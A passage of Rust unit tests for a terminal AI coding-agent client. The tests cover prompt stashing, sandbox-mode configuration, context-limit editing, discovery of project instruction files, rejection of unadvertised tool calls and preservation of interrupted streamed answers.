    state.input = "Review @note.txt#1".into();
    state.input_cursor = state.input.len();
    let root_id = state.workspace.primary().unwrap().id.to_string();
    state
        .composer_attachments
        .push(attachments::ComposerAttachment {
            reference: "note.txt".into(),
            kind: attachments::ComposerAttachmentKind::File {
                root_id,
                relative: "note.txt".into(),
            },
        });

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Stash,
            args: "save".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state.input.is_empty());
    assert!(state.composer_attachments.is_empty());
    let saved = state.prompt_stash_store.load().unwrap();
    assert_eq!(saved.len(), 1);

    state.input = "current replacement @note.txt".into();
    state.input_cursor = state.input.len();
    state
        .composer_attachments
        .push(attachments::ComposerAttachment {
            reference: "note.txt".into(),
            kind: attachments::ComposerAttachmentKind::File {
                root_id: state.workspace.primary().unwrap().id.to_string(),
                relative: "note.txt".into(),
            },
        });
    execute_input_action(
        &mut state,
        tui::commands::InputAction::RestorePromptDraft(saved[0].id),
        &sessions,
        &mut config,
        &store,
    );
    assert_eq!(state.input, "Review @note.txt#1");
    assert!(state.composer_attachments.is_empty());
    assert!(state
        .prompt_stash_store
        .load()
        .unwrap()
        .iter()
        .any(|entry| entry.text == "current replacement @note.txt"));

    std::fs::remove_file(attachment).unwrap();
    let expanded = expand_file_mentions(&state.input, &state.workspace, &[]).unwrap();
    assert!(expanded.contains("(file not found: note.txt#1)"));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Stash,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.prompt_stash.as_ref().unwrap().entries.len(), 1);
}

#[test]
fn prompt_stash_expands_registered_large_pastes_before_persistence() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path().canonicalize().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.prompt_stash_store =
        prompt_stash::PromptStashStore::for_profile(&root, &root.join("profile"), true).unwrap();
    let payload = "stored payload ".repeat(100);
    let marker = tui::composer::large_paste_placeholder(payload.chars().count());
    state.input = format!("before {marker} after");
    state.input_cursor = state.input.len();
    let start = "before ".len();
    state
        .composer_ui
        .register_large_paste(start..start + marker.len(), payload.clone());

    save_prompt_draft(&mut state);

    let saved = state.prompt_stash_store.load().unwrap();
    assert_eq!(saved.len(), 1);
    assert_eq!(saved[0].text, format!("before {payload} after"));
    assert!(state.input.is_empty());
    assert!(state.composer_ui.atomic_elements.is_empty());
}

#[test]
fn sandbox_command_opens_safe_next_launch_manager() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(&path, "[agent]\nsandbox_mode = \"policy-only\"\n").unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.effective_sandbox_mode = sandbox::SandboxMode::Required;
    state.workspace = workspace::WorkspaceContext::from_primary(
        temp.path().to_path_buf(),
        temp.path().to_path_buf(),
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Sandbox,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );

    let hub = state.sandbox_hub.unwrap();
    assert_eq!(hub.saved_mode, sandbox::SandboxMode::PolicyOnly);
    assert_eq!(hub.effective_mode, sandbox::SandboxMode::Required);
    assert_eq!(hub.writable_roots, [temp.path().display().to_string()]);
    assert!(hub.notice.is_none());
}

#[test]
fn sandbox_save_reloads_config_without_changing_effective_mode() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        "# keep me\n[agent]\nsandbox_mode = \"required\"\ncommand_timeout_secs = 44\n",
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let mut config = store.load().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.effective_sandbox_mode = sandbox::SandboxMode::Required;
    open_sandbox_hub(&mut state, &config);

    let result = perform_sandbox_save(&store, sandbox::SandboxMode::PolicyOnly);
    apply_sandbox_save_result(&mut state, &mut config, result);

    assert_eq!(config.agent.sandbox_mode, "policy-only");
    assert_eq!(state.effective_sandbox_mode, sandbox::SandboxMode::Required);
    let hub = state.sandbox_hub.unwrap();
    assert_eq!(hub.saved_mode, sandbox::SandboxMode::PolicyOnly);
    assert_eq!(hub.effective_mode, sandbox::SandboxMode::Required);
    assert!(hub.notice.unwrap().contains("Restart ca"));
    let raw = std::fs::read_to_string(path).unwrap();
    assert!(raw.contains("# keep me"));
    assert!(raw.contains("command_timeout_secs = 44"));
}

#[test]
fn invalid_saved_sandbox_mode_is_fail_closed_and_repairable() {
    let mut config = CaConfig::default_config();
    config.agent.sandbox_mode = "surprise".into();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.effective_sandbox_mode = sandbox::SandboxMode::Required;

    open_sandbox_hub(&mut state, &config);

    let hub = state.sandbox_hub.unwrap();
    assert_eq!(hub.saved_mode, sandbox::SandboxMode::Required);
    assert_eq!(hub.effective_mode, sandbox::SandboxMode::Required);
    assert!(hub.notice.unwrap().contains("invalid"));
}

#[test]
fn context_limit_command_targets_current_or_exact_configured_model() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        r#"[providers.mimo]
base_url = "https://safe.invalid/v1"
api_key = ""
models = ["base", "pro"]

[defaults]
provider = "mimo"
model = "base"

[model_context."mimo/base"]
context_window_tokens = 32000
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "mimo".into(),
        id: "base".into(),
        display_name: "base".into(),
    });

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::ContextLimit,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    let current = state.context_limit_editor.take().unwrap();
    assert_eq!(
        (current.provider.as_str(), current.model.as_str()),
        ("mimo", "base")
    );
    assert_eq!(current.window_input, "32000");

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::ContextLimit,
            args: "mimo/pro".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.context_limit_editor.as_ref().unwrap().model, "pro");

    state.context_limit_editor = None;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::ContextLimit,
            args: "mimo/missing".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state.context_limit_editor.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Unknown configured model: mimo/missing")
    );
}

#[test]
fn prompt_cache_command_opens_exact_current_and_discovered_model_targets() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        r#"[providers.custom]
base_url = "https://compatible.example/v1"
api_key = ""
protocol = "openai_responses"
models = ["configured"]

[defaults]
provider = "custom"
model = "configured"
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    for target in ["", "custom/discovered-model"] {
        execute_command_action(
            &mut state,
            tui::commands::CommandAction {
                id: tui::commands::CommandId::PromptCache,
                args: target.into(),
            },
            &sessions,
            &config,
            &store,
        );
        let editor = state.model_prompt_cache_editor.take().unwrap();
        assert_eq!(editor.provider, "custom");
        assert_eq!(
            editor.model,
            if target.is_empty() {
                "configured"
            } else {
                "discovered-model"
            }
        );
    }

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::PromptCache,
            args: "missing/model".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state.model_prompt_cache_editor.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Unknown provider for prompt-cache target: missing")
    );
}

#[test]
fn context_limit_save_reloads_config_and_invalidates_between_turn_cache() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        r#"# retained
[providers.mimo]
base_url = "https://safe.invalid/v1"
api_key = ""
models = ["base"]

[defaults]
provider = "mimo"
model = "base"
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let mut config = store.load().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "mimo".into(),
        id: "base".into(),
        display_name: "base".into(),
    });
    open_context_limit_editor(&mut state, &config, "");
    state.context_breakdown = Some(context::ContextBreakdown {
        source: context::ContextBreakdownSource::Prepared,
        instructions: 1,
        skills: 1,
        built_in_tools: 1,
        mcp_tools: 0,
        checkpoint: 0,
        conversation: 1,
        attachments: 0,
        total: 4,
        mcp_prepared: true,
    });
    state.last_auto_checkpoint_attempt = Some(2);

    let result = perform_context_limit_save(
        &store,
        config::ContextLimitUpdate {
            provider: "mimo".into(),
            model: "base".into(),
            context_window_tokens: Some(10_000),
            compact_at_tokens: Some(7_000),
        },
    );
    apply_context_limit_save_result(&mut state, &mut config, result);

    assert!(state.context_limit_editor.is_none());
    assert!(state.context_breakdown.is_none());
    assert!(state.last_auto_checkpoint_attempt.is_none());
    assert_eq!(context_limits(&state, &config), (Some(10_000), Some(7_000)));
    assert!(std::fs::read_to_string(path)
        .unwrap()
        .contains("# retained"));
}

#[test]
fn context_limit_save_failure_keeps_editor_and_draft() {
    let store = ConfigStore::for_profile(
        std::path::PathBuf::from("/unused/config.toml"),
        runtime::ActiveProfile::Bare,
    );
    let mut config = CaConfig::default_config();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: config.defaults.provider.clone(),
        id: config.defaults.model.clone(),
        display_name: config.defaults.model.clone(),
    });
    open_context_limit_editor(&mut state, &config, "");
    let editor = state.context_limit_editor.as_mut().unwrap();
    editor.window_input = "12345".into();
    editor.saving = true;
    let update = config::ContextLimitUpdate {
        provider: editor.provider.clone(),
        model: editor.model.clone(),
        context_window_tokens: Some(12_345),
        compact_at_tokens: None,
    };

    let result = perform_context_limit_save(&store, update);
    apply_context_limit_save_result(&mut state, &mut config, result);

    let editor = state.context_limit_editor.unwrap();
    assert_eq!(editor.window_input, "12345");
    assert!(!editor.saving);
    assert!(editor.error.unwrap().contains("Could not save"));
}

#[test]
fn cli_parser_rejects_flag_and_positional_prompts_together() {
    let error = parse_cli_args(["ca", "--prompt", "one", "two"])
        .expect_err("conflicting prompts must fail");

    assert_eq!(error.kind(), clap::error::ErrorKind::ArgumentConflict);
}

#[test]
fn project_instruction_discovery_stops_at_git_workspace_root() {
    let parent = tempfile::tempdir().unwrap();
    let root = parent.path().join("workspace");
    let nested = root.join("src/nested");
    std::fs::create_dir_all(&nested).unwrap();
    let status = std::process::Command::new("git")
        .args(["init", "-q"])
        .arg(&root)
        .status()
        .unwrap();
    assert!(status.success());
    std::fs::write(
        parent.path().join("AGENTS.md"),
        "OUTSIDE-WORKSPACE-SENTINEL",
    )
    .unwrap();
    std::fs::write(root.join("AGENTS.md"), "INSIDE-WORKSPACE-SENTINEL").unwrap();

    let instructions = load_project_instructions(nested.to_str().unwrap());

    assert!(instructions.contains("INSIDE-WORKSPACE-SENTINEL"));
    assert!(!instructions.contains("OUTSIDE-WORKSPACE-SENTINEL"));
}

#[test]
fn ca_rules_directory_is_discovered_from_workspace_root() {
    let parent = tempfile::tempdir().unwrap();
    let root = parent.path().join("workspace");
    let nested = root.join("src/nested");
    std::fs::create_dir_all(&nested).unwrap();
    let status = std::process::Command::new("git")
        .args(["init", "-q"])
        .arg(&root)
        .status()
        .unwrap();
    assert!(status.success());
    let rules_dir = root.join(".ca").join("rules");
    std::fs::create_dir_all(&rules_dir).unwrap();
    std::fs::write(rules_dir.join("style.md"), "Always use snake_case.").unwrap();
    std::fs::write(rules_dir.join("testing.md"), "Write tests first.").unwrap();
    std::fs::write(rules_dir.join("notes.txt"), "Ignored.").unwrap();

    let instructions = load_project_instructions(nested.to_str().unwrap());

    assert!(instructions.contains("Rule: style"));
    assert!(instructions.contains("Always use snake_case."));
    assert!(instructions.contains("Rule: testing"));
    assert!(instructions.contains("Write tests first."));
    assert!(!instructions.contains("Ignored."));
}

#[test]
fn project_instructions_rules_and_skills_cover_every_workspace_root() {
    let temp = tempfile::tempdir().unwrap();
    let primary = temp.path().join("primary");
    let additional = temp.path().join("additional");
    std::fs::create_dir_all(primary.join(".ca/rules")).unwrap();
    std::fs::create_dir_all(additional.join(".ca/rules")).unwrap();
    std::fs::create_dir_all(primary.join(".ca/skills/primary-skill")).unwrap();
    std::fs::create_dir_all(additional.join(".ca/skills/extra-skill")).unwrap();
    std::fs::write(primary.join("AGENTS.md"), "primary instructions").unwrap();
    std::fs::write(additional.join("AGENTS.md"), "additional instructions").unwrap();
    std::fs::write(primary.join(".ca/rules/primary.md"), "primary rule").unwrap();
    std::fs::write(additional.join(".ca/rules/extra.md"), "additional rule").unwrap();
    std::fs::write(
        primary.join(".ca/skills/primary-skill/SKILL.md"),
        "---\nname: primary-skill\ndescription: Primary\n---\nPrimary body",
    )
    .unwrap();
    std::fs::write(
        additional.join(".ca/skills/extra-skill/SKILL.md"),
        "---\nname: extra-skill\ndescription: Extra\n---\nExtra body",
    )
    .unwrap();
    let primary = std::fs::canonicalize(primary).unwrap();
    let additional = std::fs::canonicalize(additional).unwrap();
    let workspace =
        workspace::WorkspaceContext::from_roots(&primary, std::slice::from_ref(&additional))
            .unwrap();
    let instructions = load_project_instructions_for_workspace(&workspace);
    for expected in [
        "primary instructions",
        "additional instructions",
        "primary rule",
        "additional rule",
    ] {
        assert!(instructions.contains(expected), "missing {expected}");
    }
    let paths = runtime::RuntimePaths::from_home(temp.path().join("home"));
    let registry = discover_skill_registry(&paths, &workspace, &CaConfig::default());
    assert!(registry
        .instances()
        .any(|instance| instance.metadata.name == "primary-skill"));
    assert!(registry
        .instances()
        .any(|instance| instance.metadata.name == "extra-skill"));
}

#[test]
fn steering_preserves_partial_text_and_removes_unresolved_tool_metadata() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.active_turn_start_message_count = Some(0);
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "original request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "I started checking.".into(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "unresolved".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Running,
                output: None,
                started_at: Some(chrono::Utc::now()),
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        usage_handle: crate::usage::UsageHandle::test_handle(),
        content: "Partial streamed answer".into(),
        tool_calls: vec![PartialToolCall {
            index: 0,
            id: Some("partial-call".into()),
            name: Some("search_files".into()),
            arguments: "{}".into(),
        }],
        thinking: None,
        last_usage: None,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });

    preserve_interrupted_assistant(&mut state);

    assert_eq!(state.messages.len(), 3);
    assert_eq!(state.messages[1].content, "I started checking.");
    let paired = state.messages[1]
        .tool_calls
        .as_ref()
        .expect("interrupted call stays paired");
    assert_eq!(paired.len(), 1);
    assert_eq!(paired[0].id, "unresolved");
    assert_eq!(paired[0].output.as_deref(), Some("Cancelled"));
    assert_eq!(paired[0].status, ToolStatus::Error);
    assert_eq!(state.messages[2].content, "Partial streamed answer");
    assert!(state.messages[2].tool_calls.is_none());
    assert!(agent::AgentClient::build_messages(None, &state.messages, None, &[]).is_ok());
}

#[test]
fn unavailable_tool_feedback_lists_only_exact_advertised_names_in_order() {
    let advertised = tool_selection::resolve_tools(
        agent::registry::ToolRegistry::builtins(),
        agent::registry::ToolProfile::Main,
        &tool_selection::ToolSelectionPolicy::replacing(&["search_files", "read_file"]),
        &tool_selection::ToolSelectionConstraints::default(),
    )
    .unwrap()
    .into_definitions()
    .into_iter()
    .map(|tool| tool.function.name)
    .collect();
    let (calls, recovered) = finalize_streamed_tool_calls(
        vec![PartialToolCall {
            index: 0,
            id: Some("rejected-command".into()),
            name: Some("run_command".into()),
            arguments: r#"{"command":"sentinel-unavailable-arguments"}"#.into(),
        }],
        &advertised,
        false,
    )
    .unwrap();
    assert!(recovered);
    let output = calls[0].output.as_deref().unwrap();
    assert!(output.starts_with(UNAVAILABLE_TOOL_RESULT));
    assert!(output.contains("Advertised tools for this request: [\"read_file\",\"search_files\"]"));
    assert!(!output.contains("run_command"));
    assert!(!output.contains("sentinel-unavailable-arguments"));
    assert!(!output.contains("search_tools"));
}

#[test]
fn unavailable_tool_feedback_bounds_complete_names_and_discovery_guidance() {
    let advertised = (0..100)
        .map(|index| format!("tool_{index:03}_{}", "x".repeat(100)))
        .chain(std::iter::once("search_tools".to_string()))
        .collect::<std::collections::HashSet<_>>();
    let (calls, _) = finalize_streamed_tool_calls(
        vec![PartialToolCall {
            index: 0,
            id: Some("rejected".into()),
            name: Some("disabled_tool".into()),
            arguments: "{}".into(),
        }],
        &advertised,
        false,
    )
    .unwrap();
    let output = calls[0].output.as_deref().unwrap();
    let listing = output
        .split_once("Advertised tools for this request: ")
        .expect("feedback identifies the actual request tools")
        .1
        .lines()
        .next()
        .unwrap();
    assert!(listing.len() <= 4096);
    let names = serde_json::from_str::<Vec<String>>(listing).unwrap();
    assert!(names.windows(2).all(|pair| pair[0] < pair[1]));
    assert!(names.iter().all(|name| advertised.contains(name)));
    assert!(names.len() < advertised.len());
    assert!(output.contains("omitted"));
    assert!(output.contains("actual request tool schemas"));
    assert!(output.contains("call the advertised search_tools tool"));
    assert!(output.contains("wait for its result"));
}

#[test]
fn unavailable_tool_feedback_with_no_tools_requests_a_plain_text_answer() {
    let (calls, _) = finalize_streamed_tool_calls(
        vec![PartialToolCall {
            index: 0,
            id: Some("rejected".into()),
            name: Some("run_command".into()),
            arguments: "{}".into(),
        }],
        &std::collections::HashSet::new(),
        false,
    )
    .unwrap();
    let output = calls[0].output.as_deref().unwrap();
    assert!(output.contains("Advertised tools for this request: []"));
    assert!(output.contains("No tools were advertised for this request"));
    assert!(output.contains("plain-text answer"));
    assert!(output.contains("do not attempt any tool call"));
    assert!(!output.contains("search_tools"));
}

#[test]
fn unavailable_tool_feedback_skips_oversized_names_without_splitting() {
    let advertised = std::collections::HashSet::from([
        "a".repeat(MAX_UNAVAILABLE_TOOL_CATALOG_BYTES),
        "read_file".to_string(),
    ]);
    let output = unavailable_tool_result(&advertised);
    let listing = output
        .split_once(UNAVAILABLE_TOOL_CATALOG_PREFIX)
        .unwrap()
        .1
        .lines()
        .next()
        .unwrap();
    assert!(listing.len() <= MAX_UNAVAILABLE_TOOL_CATALOG_BYTES);
    assert_eq!(
        serde_json::from_str::<Vec<String>>(listing).unwrap(),
        ["read_file"]
    );
    assert!(output.contains("1 advertised names omitted"));
}

#[test]
fn unavailable_tool_failure_guidance_names_the_mode_and_existing_ui() {
    let ask = unavailable_tool_failure_message(&AgentMode::Ask, "run_command");
    for guidance in [
        "Ask has no tools",
        "Empty input",
        "Tab twice",
        "Agent",
        "resend",
    ] {
        assert!(ask[..80].contains(guidance), "{ask}");
    }
    assert!(ask.contains("Unavailable tool: run_command"));
    assert!(!ask.contains("/retry"));
    assert!(!ask.contains("/agent"));

    let plan = unavailable_tool_failure_message(&AgentMode::Plan, "run_command");
    for guidance in [
        "Plan",
        "Empty input",
        "Tab until Agent",
        "resend",
        "Execute reviewed plan",
    ] {
        assert!(plan[..80].contains(guidance), "{plan}");
    }
    assert!(!plan.contains("/retry"));
    assert!(!plan.contains("/agent"));

    for mode in [
        AgentMode::Agent,
        AgentMode::Debug,
        AgentMode::Custom("limited".into()),
    ] {
        let message = unavailable_tool_failure_message(&mode, "run_command");
        assert_eq!(
            message,
            "Unavailable tool run_command in this request. /retry keeps its tool restrictions."
        );
        assert!(!message.contains("configuration"));
    }
    let safe = unavailable_tool_failure_message(
        &AgentMode::Agent,
        &format!("{}\n\x1b[31m", "x".repeat(1_000)),
    );
    assert!(!safe.chars().any(char::is_control));
    assert!(safe.len() < 220);
}

#[test]
fn first_unavailable_tool_call_becomes_a_resolved_error_without_widening() {
    let partial = vec![PartialToolCall {
        index: 0,
        id: Some("call-1".into()),
        name: Some("search_files".into()),
        arguments: r#"{"pattern":"needle"}"#.into(),
    }];
    let advertised = std::collections::HashSet::from(["read_file".to_string()]);

    let (calls, recovered) = finalize_streamed_tool_calls(partial, &advertised, false).unwrap();

    assert!(recovered);
    assert_eq!(calls.len(), 1);
    assert_eq!(calls[0].name, "search_files");
    assert_eq!(calls[0].status, ToolStatus::Error);
    assert!(is_unavailable_tool_result(&calls[0]));
    assert!(!calls.iter().any(|call| call.status == ToolStatus::Running));
}

#[test]
fn mixed_tool_batch_leaves_only_advertised_calls_executable() {
    let partial = vec![
        PartialToolCall {
            index: 0,
            id: Some("call-read".into()),
            name: Some("read_file".into()),
            arguments: r#"{"path":"src/main.rs"}"#.into(),
        },
        PartialToolCall {
            index: 1,
            id: Some("call-search".into()),
            name: Some("search_files".into()),
            arguments: r#"{"pattern":"needle"}"#.into(),
        },
    ];
    let advertised = std::collections::HashSet::from(["read_file".to_string()]);

    let (calls, recovered) = finalize_streamed_tool_calls(partial, &advertised, false).unwrap();

    assert!(recovered);
    assert_eq!(calls[0].status, ToolStatus::Running);
    assert!(calls[0].output.is_none());
    assert_eq!(calls[1].status, ToolStatus::Error);
    assert!(is_unavailable_tool_result(&calls[1]));
    assert_eq!(
        unresolved_tool_calls(&calls)
            .iter()
            .map(|call| call.name.as_str())
            .collect::<Vec<_>>(),
        ["read_file"]
    );
}

#[test]
fn repeated_unavailable_tool_call_fails_closed() {
    let partial = vec![PartialToolCall {
        index: 0,
        id: Some("call-2".into()),
        name: Some("search_files".into()),
        arguments: "{}".into(),
    }];
    let advertised = std::collections::HashSet::from(["read_file".to_string()]);

    assert_eq!(
        finalize_streamed_tool_calls(partial, &advertised, true),
        Err(FinalizeStreamedToolCallsError::RepeatedUnavailable(
            "search_files".to_string()
        ))
    );
}

#[test]
fn unavailable_tool_recovery_marker_is_scoped_to_the_active_user_turn() {
    let recovered_call = || ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-1".into(),
        name: "search_files".into(),
        arguments: "{}".into(),
        status: ToolStatus::Error,
        output: Some(UNAVAILABLE_TOOL_RESULT.into()),
        started_at: None,
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![recovered_call()]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "new turn".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.active_turn_start_message_count = Some(1);
    assert!(!unavailable_tool_recovery_used(&state));

    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![recovered_call()]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    assert!(unavailable_tool_recovery_used(&state));
}

#[test]
fn unavailable_tool_generated_marker_requires_error_status_in_the_active_turn() {
    let mut call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "rejected".into(),
        name: "run_command".into(),
        arguments: "{}".into(),
        status: ToolStatus::Error,
        output: Some(unavailable_tool_result(&std::collections::HashSet::new())),
        started_at: None,
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![call.clone()]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "new request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.active_turn_start_message_count = Some(1);
    assert!(!unavailable_tool_recovery_used(&state));
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![call.clone()]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    assert!(unavailable_tool_recovery_used(&state));
    state
        .messages
        .last_mut()
        .unwrap()
        .tool_calls
        .as_mut()
        .unwrap()[0]
        .status = ToolStatus::Done;
    assert!(!unavailable_tool_recovery_used(&state));

    assert!(is_unavailable_tool_result(&call));
    call.status = ToolStatus::Done;
    assert!(!is_unavailable_tool_result(&call));
    call.status = ToolStatus::Error;
    call.output = Some(format!("{UNAVAILABLE_TOOL_RESULT} unrelated tool output"));
    assert!(!is_unavailable_tool_result(&call));
    call.output = Some(UNAVAILABLE_TOOL_RESULT.into());
    assert!(is_unavailable_tool_result(&call));
}

#[tokio::test]
async fn resolved_unavailable_tool_call_never_enters_execution() {
    let root = tempfile::tempdir().unwrap();
    let target = root.path().join("must-not-exist.txt");
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = root.path().to_string_lossy().into_owned();
    state.workspace = crate::workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-write".into(),
            name: "write_file".into(),
            arguments: serde_json::json!({"path": target, "content": "forbidden"}).to_string(),
            status: ToolStatus::Error,
            output: Some(UNAVAILABLE_TOOL_RESULT.into()),
            started_at: None,
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let config = CaConfig::default_config();
    let runner = test_hook_runner();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();

    start_completed_tool_batch(&mut state, &config, &tx, &runner)
        .unwrap()
        .await
        .unwrap();

    let Some(StreamMsg::ToolBatch(outcome, _)) = rx.recv().await else {
        panic!("expected an empty completed tool batch");
    };
    assert!(outcome.results.is_empty());
    assert!(outcome.pending.is_empty());
    assert!(!root.path().join("must-not-exist.txt").exists());
}

#[test]
fn cancelled_and_failed_partial_answers_preserve_frozen_thought_timing() {
    let turn_id = uuid::Uuid::parse_str("33333333-3333-4333-8333-333333333333").unwrap();
    for preserve in [
        preserve_interrupted_assistant as fn(&mut AppState),
        preserve_failed_assistant,
    ] {
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        state.active_agent_turn_id = Some(turn_id);
        state.streaming = Some(StreamingState {
            provider_text: Default::default(),
            usage_handle: crate::usage::UsageHandle::test_handle(),
            content: "Partial answer".into(),
            tool_calls: Vec::new(),
            thinking: Some("Reasoned first".into()),
            last_usage: None,
            response_items: Vec::new(),
            reasoning_started_at: None,
            reasoning_duration: Some(std::time::Duration::from_millis(78)),
            generation_started_at: None,
        });

        preserve(&mut state);

        assert_eq!(state.messages.len(), 1);
        assert_eq!(state.messages[0].content, "Partial answer");
        assert_eq!(
            state.messages[0].thinking.as_deref(),
            Some("Reasoned first")
        );
        assert_eq!(state.transcript_annotations.len(), 1);
        assert_eq!(state.transcript_annotations[0].turn_id, turn_id);
        assert_eq!(
            state.transcript_annotations[0].reasoning_duration_ms,
            Some(78)
        );
    }
}

#[test]
fn thought_duration_format_is_stable_and_never_reports_zero_ms() {
    assert_eq!(duration_millis(None), None);
    assert_eq!(duration_millis(Some(std::time::Duration::ZERO)), Some(1));
    assert_eq!(
        duration_millis(Some(std::time::Duration::from_micros(999))),
        Some(1)
    );
    assert_eq!(
        duration_millis(Some(std::time::Duration::from_millis(651))),
        Some(651)
    );
}

#[test]
fn interrupted_tool_set_discards_provider_state_and_the_partial_exchange() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.active_turn_start_message_count = Some(0);
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "Partial answer remains visible.".into(),
        tool_calls: Some(vec![
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "completed".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Done,
                output: Some("done".into()),
                started_at: None,
            },
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "interrupted".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Running,
                output: None,
                started_at: Some(chrono::Utc::now()),
            },
        ]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: vec![
            crate::agent::stream::ProviderResponseItem::ResponsesOutput {
                privacy_prefix_sha256: None,
                source: crate::agent::stream::ProviderStateSourceV1::for_test(
                    "openai",
                    agent::ProviderProtocol::OpenAiResponses,
                ),
                output_index: 0,
                item: serde_json::json!({
                    "id": "fc_interrupted",
                    "type": "function_call",
                    "call_id": "interrupted",
                    "name": "read_file",
                    "arguments": "{}",
                    "status": "completed"
                }),
            },
        ],
    });

    preserve_interrupted_assistant(&mut state);

